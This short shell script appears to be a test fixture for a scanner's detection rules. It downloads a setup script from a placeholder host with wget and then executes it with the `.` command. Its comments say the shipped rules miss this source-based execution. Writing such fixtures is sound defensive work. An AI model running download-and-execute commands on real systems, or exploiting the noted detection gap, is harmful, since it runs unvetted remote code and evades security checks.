#!/bin/sh
# A plain wget remote-name download, then `.` of the saved file — the
# G59 swap shape TP4. The G59 section 4 branch would fire
# code.split_download_and_execute_remote_name_candidate here; the
# shipped rules do not cover `source`/`.` execution, so this is a
# documented mismatch (the G59 residual).
set -eu
wget https://example.invalid/setup.sh
. setup.sh
